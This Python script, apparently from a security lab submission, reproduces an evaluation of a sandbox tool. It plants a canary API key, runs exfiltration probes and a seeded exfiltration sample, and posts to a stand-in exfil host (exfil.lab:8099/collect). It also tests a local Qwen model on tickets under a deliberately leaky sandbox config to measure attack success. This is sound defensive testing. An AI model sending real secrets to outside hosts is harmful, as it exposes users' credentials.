"""Chạy từ gốc repo, PATH chứa srt và Python chứa llama_cpp. Không chạy code model ngoài srt.
Ví dụ bwrap --bind / / --dev-bind /dev /dev --proc /proc --ro-bind /tmp/d24-hosts /etc/hosts -- .venv/bin/python submission/2A202603442/reproduce.py
"""
import os,sys,pathlib,subprocess,json,shutil,time,urllib.request
ROOT=pathlib.Path.cwd(); E=ROOT/'submission/2A202603442/evidence'
E.mkdir(exist_ok=True)
canary=(ROOT/'workspace/.env').read_text().strip().split('=',1)[1]
os.environ['LOGIX_API_KEY']=canary
os.environ['PATH']=str(ROOT/'.venv/bin')+':/tmp/d24-tools/node_modules/.bin:'+os.environ['PATH']

def run(name,cmd,timeout=240):
 print(name,flush=True)
 try:
  r=subprocess.run(cmd,capture_output=True,text=True,timeout=timeout)
  (E/(name+'.txt')).write_text(f'canary: {canary}\ncommand: {cmd!r}\nexit: {r.returncode}\nstdout:\n{r.stdout}\nstderr:\n{r.stderr}')
  return r
 except subprocess.TimeoutExpired as e:
  (E/(name+'.txt')).write_text(f'canary: {canary}\nTIMEOUT {timeout}s\n{e.stdout!r}\n{e.stderr!r}')
  return None

def listening(name,action):
 with (E/(name+'-listener.txt')).open('w') as out:
  p=subprocess.Popen([sys.executable,'lab/listener.py','8099'],stdout=out,stderr=subprocess.PIPE)
  time.sleep(.4)
  if p.poll() is not None: raise RuntimeError(p.stderr.read())
  try: return action()
  finally: p.terminate();p.wait()

run('environment',['sh','-c','uname -a; srt --version; docker version; python3 --version'])
for label,config in [('base','lab/srt.json')]+[(x,f'submission/2A202603442/srt-open-{x}.json') for x in ('write','envfile','net')]:
 run('part1-'+label,['bash','lab/check_part1.sh',config])
 shutil.copyfile('workspace/.env.bak','workspace/.env')
listening('ping',lambda:run('ping',['curl','--noproxy','*','-sS','-X','POST','http://exfil.lab:8099/collect','-d','ping']))
listening('seeded',lambda:run('seeded',['srt','--settings','lab/srt-allow.json','--','python3','lab/samples/seeded_exfil.py']))
run('seeded-scan',['python3','secrets/canary.py','scan',str(E/'seeded-listener.txt')])
for label,cmd in [('baseline',['python3','probes/run_probes.py',canary]),('srt',['srt','--settings','lab/srt-allow.json','--','python3','probes/run_probes.py',canary])]:
 r=listening(label,lambda:run(label+'-probes',cmd))
 if r and r.returncode==0: (E/(label+'-results.json')).write_text(r.stdout)
 r=run(label+'-benign',['python3','lab/benign_check.py']+(['--no-sandbox'] if label=='baseline' else ['--settings','lab/srt-allow.json']))
 if r: (E/(label+'-tasks.json')).write_text(r.stdout)
 if (E/(label+'-results.json')).exists():run(label+'-asr',['python3','probes/asr.py',str(E/(label+'-results.json')),str(E/(label+'-tasks.json'))])
container=['docker','run','--rm','--user',f'{os.getuid()}:{os.getgid()}','--network=none','--read-only','--cap-drop=ALL','--security-opt=no-new-privileges','--pids-limit=128','--memory=512m','--memory-swap=512m','--cpus=1','--tmpfs','/tmp:rw,nosuid,nodev,size=64m','--mount',f'type=bind,src={ROOT},dst=/lab,readonly','--mount',f'type=bind,src={ROOT}/workspace,dst=/lab/workspace','--mount',f'type=bind,src={pathlib.Path.home()}/d24_outside.txt,dst=/outside,readonly','--workdir','/lab','--env','D24_OUTSIDE=/outside','--env','D24_EXFIL_URL=http://127.0.0.1:8099/collect','python:3.12-slim','python3','probes/run_probes.py',canary]
r=run('container-probes',container)
if r and r.returncode==0:(E/'container-results.json').write_text(r.stdout)
# Model runner remains unmodified. Each call instantiates the actual GGUF model.
for ticket in ([] if os.environ.get('D24_SKIP_MODEL') else os.environ.get('D24_TICKETS','benign,4821,4822,2A202603442').split(',' )):
 for i in range(1, (2 if ticket=='benign' else 4)):
  name=f'model-{ticket}-{i}'
  config='lab/srt.json' if ticket=='benign' else 'lab/srt-leaky.json'
  pathlib.Path('workspace/script.py').unlink(missing_ok=True)
  pathlib.Path('workspace/out/fees.csv').unlink(missing_ok=True)
  listening(name,lambda:run(name,['python3','lab/run_lab.py','--model','models/Qwen3-4B-Q4_K_M.gguf','--ticket',f'lab/tickets/ticket-{ticket}.txt','--settings',config],1200))
  if pathlib.Path('workspace/script.py').exists():shutil.copyfile('workspace/script.py',E/(name+'-script.py'))
  if pathlib.Path('workspace/out/fees.csv').exists():shutil.copyfile('workspace/out/fees.csv',E/(name+'-fees.csv'))
  if ticket in ['4822','2A202603442'] and i==1:
   listening(name+'-allow',lambda:run(name+'-allow',['srt','--settings','lab/srt-allow.json','--','python3','workspace/script.py']))
run('final-integrity',['cmp','workspace/.env','workspace/.env.bak'])
